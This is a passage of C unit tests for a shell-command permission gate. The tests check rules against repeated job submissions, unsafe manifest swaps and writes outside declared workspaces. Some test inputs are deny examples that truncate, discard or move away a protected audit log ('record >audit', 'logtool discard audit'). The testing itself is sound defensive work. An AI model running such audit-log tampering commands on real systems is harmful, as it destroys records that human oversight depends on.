      .command = OPERAND_TEXT("submit_job"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 404,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_RETRY_KEY,
                .owner_policy = owner,
                .operand_model = &model},
      .action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A; submit_job B", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t retry = check(gate, "submit_job A; submit_job A",
                                   SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 404);
  CHECK(!memcmp(graph.nodes[retry.first_owner].cmd.tokens[1], "A", 1));
  check(gate, "submit_job A; submit_job ./A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job Key; submit_job key", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job 'release 1'; submit_job release\\ 1",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  check(gate, "submit_job a/b; submit_job 'a/b'", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 404);
  check(gate, "if probe; then submit_job A; else submit_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then submit_job A; else submit_job B; fi; submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  check(gate, "if probe; then submit_job A; exit 0; fi; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A || submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 404);
  check(gate, "submit_job A; true || submit_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A; false && submit_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A; true <settings || submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 404);
  check(gate, "submit_job ''", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  check(gate, "submit_job \"$key\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  check(gate, "submit_job A | submit_job B", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        404);
  check(gate, "false && submit_job \"$key\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "submit_job Z; if probe; then submit_job A; exit 0; fi; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job Z; if probe; then submit_job A; fi; submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  model.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("key=");
  model.unresolved_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("key=?");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job key=A; submit_job key=B", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job key=A; submit_job 'key=A'", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 404);
  check(gate, "submit_job key=", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  check(gate, "submit_job ref=A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  check(gate, "submit_job 'key=?later'", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        404);
  model.operand_prefix = model.unresolved_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  model.from_end = true;
  model.argument = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job stage A; submit_job prod A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 404);
  check(gate, "submit_job stage A; submit_job stage B", SG_EFFECT_NO_MATCH, 0,
        0);
  model.from_end = false;
  model.argument = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* A broad command policy can select forms the narrower key model
   * cannot interpret. Only the owner policy can exclude those forms. */
  st_policy_t *narrow = command_policy("submit_job keyed *");
  model.shape_policy = narrow;
  model.argument = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job keyed A; submit_job keyed B", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "submit_job opaque A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  rule.first.owner_policy = narrow;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job opaque A", SG_EFFECT_NO_MATCH, 0, 0);
  model.shape_policy = shape;
  model.argument = 1;
  rule.first.owner_policy = owner;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = "/project/A";
  invalid.first.path_length = sizeof("/project/A") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  sg_effect_operand_model_t no_file = model;
  no_file.no_file = (sg_effect_operand_bytes_t)OPERAND_TEXT("-");
  invalid.first.operand_model = &no_file;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "submit_job A; submit_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        404);
  /* A hit for one operand slot must not hide a different repeated key
   * in a later rule, or substitute one rule's identity for another. */
  static sg_effect_rule_t shared[5000];
  for (size_t j = 0; j < sizeof shared / sizeof *shared; ++j) {
    shared[j] = rule;
    shared[j].id = 10000u + j;
  }
  sg_effect_operand_model_t second = model;
  second.argument = 2;
  shared[4999].first.operand_model = &second;
  CHECK(sg_gate_set_effect_rules(gate, shared, 5000) == SG_OK);
  check(gate, "submit_job A alpha; submit_job B beta", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "submit_job A common; submit_job B common", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* A full key arena must leave the requirement unproved rather than
   * silently ignoring a later selected attempt. */
  enum { KEY_LENGTH = 240, KEY_COUNT = 35 };
  char long_batch[KEY_COUNT * (KEY_LENGTH + 16) + 1];
  size_t end = 0;
  for (size_t j = 0; j < KEY_COUNT; ++j) {
    memcpy(long_batch + end, "submit_job ", 11);
    end += 11;
    memset(long_batch + end, 'a', KEY_LENGTH);
    long_batch[end] = (char)('A' + j / 26u);
    long_batch[end + 1u] = (char)('A' + j % 26u);
    end += KEY_LENGTH;
    long_batch[end++] = ';';
    long_batch[end++] = ' ';
  }
  long_batch[end] = 0;
  size_t boundary = (KEY_COUNT - 1u) * (KEY_LENGTH + 13u);
  long_batch[boundary] = 0;
  check(gate, long_batch, SG_EFFECT_NO_MATCH, 0, 0);
  long_batch[boundary] = 's';
  sg_effect_result_t capacity =
      check(gate, long_batch, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 404);
  CHECK(graph.nodes[capacity.first_owner].cmd.tokens[0] ==
        long_batch + boundary);
  sg_gate_free(gate);
  st_policy_free(narrow);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_many_route_selectors(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("commit_record *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {
      .shape_policy = commands,
      .command = OPERAND_TEXT("commit_record"),
      .argument = 1,
  };
  static sg_effect_rule_t rules[5000];
  for (size_t j = 0; j < sizeof(rules) / sizeof(*rules); ++j)
    rules[j] = (sg_effect_rule_t){
        .id = j + 1u,
        .outcome = SG_VERDICT_DENY,
        .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                  .owner_policy = commands,
                  .operand_model = &model},
        .action = SG_EFFECT_REQUIRE_NO_FILE_RETRY,
    };
  rules[4999].action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET;
  CHECK(sg_gate_set_effect_rules(gate, rules, 5000) == SG_OK);
  check(gate, "commit_record a", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "commit_record a; commit_record b", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 5000);
  check(gate, "commit_record a; commit_record a", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 1);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_protected_declared_operand(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("logtool discard *");
  add_command_pattern(commands, "logtool inspect *");
  add_command_pattern(commands, "swap_log * *");
  add_command_pattern(commands, "record");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *discard = command_policy("logtool discard *");
  sg_effect_operand_model_t model = {
      .shape_policy = discard,
      .command = OPERAND_TEXT("logtool"),
      .argument = 2,
  };
  sg_effect_rule_t rules[] = {
      {.id = 145,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_DENY_IF,
       .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .path = "/project/audit",
                 .path_length = sizeof("/project/audit") - 1,
                 .owner_policy = discard,
                 .operand_model = &model}},
      {.id = 146,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_DENY_IF,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT_NONAPPEND,
                 .path = "/project/audit",
                 .path_length = sizeof("/project/audit") - 1}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  sg_effect_result_t got = check(gate, "logtool discard ./audit",
                                 SG_EFFECT_MATCH, SG_VERDICT_DENY, 145);
  CHECK(got.first_edge == UINT32_MAX);
  check(gate, "logtool inspect audit", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "logtool discard other", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "record >>audit", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "record >audit", SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check_with_limits(gate, "[[ a == a ]] | &>>audit", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t truncate =
      check_with_limits(gate, "[[ a == a ]] | &>audit", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  CHECK(truncate.first_edge < graph.edge_count);
  const uint32_t file = graph.edges[truncate.first_edge].to;
  unsigned descriptors = 0;
  for (uint32_t i = 0; i < graph.edge_count; ++i) {
    const shell_dep_edge_t *edge = &graph.edges[i];
    if (edge->type == SHELL_EDGE_FD_OPEN &&
        edge->from == truncate.first_owner && edge->to == file) {
      CHECK(edge->source_fd == 1 || edge->source_fd == 2);
      descriptors |= 1u << edge->source_fd;
    }
  }
  CHECK(descriptors == ((1u << 1) | (1u << 2)));
  check_with_limits(gate, "[[ a == a ]] | 1<>audit", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 146);
  check_with_limits(gate, "[[ a == a ]] | 1<>other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t both =
      check_with_limits(gate, "[[ a == a ]] | 1<>audit", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  CHECK(both.first_edge < graph.edge_count);
  const uint32_t journal = graph.edges[both.first_edge].to;
  bool incoming = false, setup = false;
  for (uint32_t i = 0; i < graph.edge_count; ++i) {
    const shell_dep_edge_t *edge = &graph.edges[i];
    incoming |=
        edge->from == journal && edge->to == both.first_owner &&
        edge->target_fd == 1 &&
        (edge->type == SHELL_EDGE_READ || edge->type == SHELL_EDGE_FD_OPEN);
    setup |= edge->from == both.first_owner && edge->to == journal &&
             edge->source_fd == 1 && edge->type == SHELL_EDGE_FD_OPEN &&
             !(edge->flags & SHELL_DEP_EDGE_FLAG_FD_OPEN_APPEND);
  }
  CHECK(incoming && setup);
  check_with_limits(gate, "[[ a == a ]] | record 0>>audit", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "[[ a == a ]] | record 0>audit", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  check_with_limits(gate, "[[ a == a ]] | record 1<audit", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "[[ a == a ]] | record >>audit 2>&1", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "[[ a == a ]] | record >audit 2>&1", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  check_with_limits(gate, "[[ a == a ]] | record >>audit 1>&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "[[ a == a ]] | record >audit 1>&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  check_with_limits(gate, "[[ a == a ]] | record >>audit 2>&1-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "[[ a == a ]] | record >audit 2>&1-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  check_with_limits(gate, "record >>audit 2>&1- 2>&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "record >audit 2>&1- 2>&-", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 146);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_HERESTRING) == SG_OK);
  check_with_limits(gate, "{ record; } <<<data >>audit", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ record; } >>audit <<<data", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ record; } <<<data >audit", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  check_with_limits(gate, "{ record; } 9>>audit 8>&9- 8>&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ record; } 9>audit 8>&9- 8>&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  check_with_limits(gate, "{ record; } >>audit 2>&1- 2>&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ record; } >audit 2>&1- 2>&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 146);
  /* A replacement can publish onto the log or move the log away. The
   * declared pair uses the same protected key, but each role is checked
   * independently. Unknown selected operands require review. */
  st_policy_t *replace = command_policy("swap_log * *");
  sg_effect_operand_model_t from = model, to = model;
  from.shape_policy = to.shape_policy = replace;
  from.command = to.command =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("swap_log");
  from.argument = 1;
  to.argument = 2;
  sg_effect_rule_t append_only[] = {rules[0], rules[1], rules[0], rules[0]};
  for (size_t j = 0; j < sizeof append_only / sizeof *append_only; ++j)
    append_only[j].action = SG_EFFECT_RESTRICT_ON_MATCH;
  append_only[1].first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  append_only[2].id = 4870;
  append_only[2].first.owner_policy = replace;
  append_only[2].first.operand_model = &from;
  append_only[3].id = 4871;
  append_only[3].first.owner_policy = replace;
  append_only[3].first.operand_model = &to;
  CHECK(sg_gate_set_effect_rules(gate, append_only, 4) == SG_OK);
  check_with_limits(gate, "record >>audit; swap_log tmp other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "record >audit >other", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 146);
  check_with_limits(gate, "logtool discard audit", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 145);
  check_with_limits(gate, "swap_log tmp ./audit", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4871);
  check_with_limits(gate, "swap_log /project/audit rotated", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4870);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4870);
  check_with_limits(gate, "record >\"$target\"", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_REVIEW, 146);
  check_with_limits(gate, "logtool discard \"$target\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 145);
  check_with_limits(gate, "swap_log tmp \"$target\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 4870);
  check_with_limits(gate, "swap_log \"$target\" rotated", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 4870);
  check_with_limits(gate, "swap_log audit \"$target\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 4870);

  sg_gate_free(gate);
  st_policy_free(replace);
  st_policy_free(discard);
  st_policy_free(commands);
}

static void test_same_command_operand_pair(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *move = command_policy("swap_file * *");
  CHECK(sg_gate_add_policy_borrowed(gate, move, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t src = {
      .shape_policy = move,
      .command = OPERAND_TEXT("swap_file"),
      .argument = 1,
  };
  sg_effect_operand_model_t dst = {
      .shape_policy = move,
      .command = OPERAND_TEXT("swap_file"),
      .from_end = true,
  };
  sg_effect_rule_t rule = {
      .id = 147,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = move,
                .operand_model = &src},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = move,
                 .operand_model = &dst},
      .join = SG_EFFECT_JOIN_OPERANDS | SG_EFFECT_JOIN_FILE,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t got = check(gate, "swap_file stage ./stage",
                                 SG_EFFECT_MATCH, SG_VERDICT_DENY, 147);
  CHECK(got.first_owner == got.second_owner && got.second_edge == UINT32_MAX);
  check(gate, "swap_file stage live; swap_file live stage", SG_EFFECT_NO_MATCH,
        0, 0);
  dst.argument = 1; /* argv[1], expressed by a distinct model from the end. */
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "swap_file stage stage", SG_EFFECT_NO_MATCH, 0, 0);

  dst.argument = 0;
  rule.join = SG_EFFECT_JOIN_OPERANDS;
  rule.first.path = "/project/unvetted";
  rule.first.path_length = sizeof("/project/unvetted") - 1;
  rule.second.path = "/project/live";
  rule.second.path_length = sizeof("/project/live") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "swap_file unvetted live", SG_EFFECT_MATCH, SG_VERDICT_DENY, 147);
  check(gate, "swap_file unvetted other; swap_file stage live",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(move);
}

static void test_staged_manifest_publication(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("assemble_manifest *");
  add_command_pattern(commands, "replace_manifest * *");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *assemble = command_policy("assemble_manifest *");
  st_policy_t *replace = command_policy("replace_manifest * *");
  sg_effect_operand_model_t producer = {.shape_policy = assemble,
                                        .command =
                                            OPERAND_TEXT("assemble_manifest"),
                                        .argument = 1};
  sg_effect_operand_model_t src = {.shape_policy = replace,
                                   .command = OPERAND_TEXT("replace_manifest"),
                                   .argument = 1};
  sg_effect_operand_model_t dst = {.shape_policy = replace,
                                   .command = OPERAND_TEXT("replace_manifest"),
                                   .from_end = true};
  sg_effect_clause_t source = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                               .owner_policy = replace,
                               .operand_model = &src};
  sg_effect_clause_t dest = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                             .owner_policy = replace,
                             .operand_model = &dst};
  sg_effect_rule_t rows[] = {
      {.id = 4853,
       .action = SG_EFFECT_REQUIRE_DISTINCT_FILE_OPERANDS,
       .outcome = SG_VERDICT_DENY,
       .first = source,
       .second = dest,
       .join = SG_EFFECT_JOIN_OPERANDS},
      {.id = 4854,
       .action = SG_EFFECT_REQUIRE,
       .outcome = SG_VERDICT_DENY,
       .first = {.kind = SG_EFFECT_COMMAND_FILE_IN_TREE,
                 .path = "/project/stage",
                 .path_length = sizeof("/project/stage") - 1u,
                 .owner_policy = replace,
                 .operand_model = &src}},
      {.id = 4855,
       .action = SG_EFFECT_REQUIRE,
       .outcome = SG_VERDICT_DENY,
       .first = {.kind = SG_EFFECT_COMMAND_FILE_IS,
                 .path = "/project/live",
                 .path_length = sizeof("/project/live") - 1u,
                 .owner_policy = replace,
                 .operand_model = &dst}},
      {.id = 4856,
       .action = SG_EFFECT_REQUIRE_FRESH_FILE_CAPTURED,
       .outcome = SG_VERDICT_DENY,
       .first = source,
       .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                  .owner_policy = assemble,
                  .operand_model = &producer},
       .join = SG_EFFECT_JOIN_FILE},
  };
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  CHECK(sg_gate_set_effect_rules(gate, rows, 4) == SG_OK);
  check_with_limits(
      gate,
      "assemble_manifest stage/next && replace_manifest ./stage/next live",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "replace_manifest stage/next live", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4856);
  check_with_limits(
      gate, "assemble_manifest stage/other && replace_manifest stage/next live",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4856);
  check_with_limits(
      gate, "assemble_manifest stage/next; replace_manifest stage/next live",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4856);
  check_with_limits(gate,
                    "assemble_manifest stage/next && { : >stage/next >log; "
                    "replace_manifest stage/next live; }",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4856);
  check_with_limits(
      gate, "assemble_manifest outside && replace_manifest outside live",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4854);
  check_with_limits(
      gate, "assemble_manifest stage/next && replace_manifest stage/next other",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4855);
  check_with_limits(gate,
                    "assemble_manifest stage/next && replace_manifest "
                    "stage/next ./stage/next",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4853);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4853);
  check_with_limits(gate, "false && replace_manifest live live", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  CHECK(sg_gate_set_effect_rules(gate, rows, 1) == SG_OK);
  check(gate, "replace_manifest stage/next \"$target\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4853);
  check(gate, "replace_manifest stage/../live live", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4853);
  dst.argument = 1; /* Select the same logical field via a different model. */
  CHECK(sg_gate_set_effect_rules(gate, rows, 1) == SG_OK);
  check(gate, "replace_manifest stage/next live", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4853);
  sg_effect_rule_t invalid = rows[0];
  invalid.second.owner_policy = assemble;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rows[0];
  invalid.join |= SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  sg_effect_rule_t siblings = {
      .id = 4857,
      .action = SG_EFFECT_REQUIRE_SIBLING_FILE_OPERANDS,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = replace,
                .operand_model = &src},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = replace,
                 .operand_model = &dst},
      .join = SG_EFFECT_JOIN_OPERANDS,
  };
  src.argument = 1;
  src.from_end = false;
  dst.argument = 0;
  dst.from_end = true;
  CHECK(sg_gate_set_effect_rules(gate, &siblings, 1) == SG_OK);
  check(gate, "replace_manifest ./live.next /project/live", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "replace_manifest /next /current", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "replace_manifest stage/next stage2/live", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4857);
  check(gate, "replace_manifest ./live /project/live", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4857);
  check(gate, "replace_manifest / /current", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4857);
  check(gate, "replace_manifest stage/../live.next live", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4857);
  check(gate, "replace_manifest \"$staged\" live", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4857);
  sg_gate_free(gate);
  st_policy_free(replace);
  st_policy_free(assemble);
  st_policy_free(commands);
}

static void test_declared_job_workspace(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("write_job * *");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *owner = command_policy("write_job * *");
  st_policy_t *shape = command_policy("write_job jobs/alpha *");
  add_command_pattern(shape, "write_job jobs/beta *");
  add_command_pattern(shape, "write_job ./jobs/beta *");
  add_command_pattern(shape, "write_job jobs/alpha/../beta *");
  sg_effect_operand_model_t root = {.shape_policy = shape,
                                    .command = OPERAND_TEXT("write_job"),
                                    .argument = 1};
  sg_effect_operand_model_t target = {.shape_policy = shape,
                                      .command = OPERAND_TEXT("write_job"),
                                      .argument = 2};
  sg_effect_rule_t rule = {
      .id = 4857,
      .action = SG_EFFECT_REQUIRE_FILE_OPERAND_BELOW_ROOT,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_OPERANDS,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = owner,
                .operand_model = &target},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = owner,
                 .operand_model = &root},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "write_job jobs/alpha jobs/alpha/log; "
        "write_job ./jobs/beta /project/jobs/beta/results/out",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "write_job jobs/alpha jobs/alpha/log; "
        "write_job jobs/beta jobs/alpha/out",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4857);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4857);
  check(gate, "write_job jobs/alpha jobs/alpha-old/out", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4857);
  check(gate, "write_job jobs/alpha ./jobs/alpha", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4857);
  check(gate, "write_job jobs/alpha jobs/alpha/../beta/out", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4857);
  check(gate, "write_job jobs/alpha/../beta jobs/beta/out", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4857);
  check(gate, "write_job jobs/gamma jobs/gamma/out", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4857);
  check(gate, "write_job \"$workspace\" jobs/alpha/out", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4857);
  check(gate, "write_job jobs/alpha \"$target\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4857);
  check(gate, "false && write_job jobs/beta jobs/alpha/out", SG_EFFECT_NO_MATCH,
        0, 0);

  sg_effect_rule_t invalid = rule;
  sg_effect_operand_model_t other = root;
  other.command = (sg_effect_operand_bytes_t)OPERAND_TEXT("other_job");
  invalid.second.operand_model = &other;
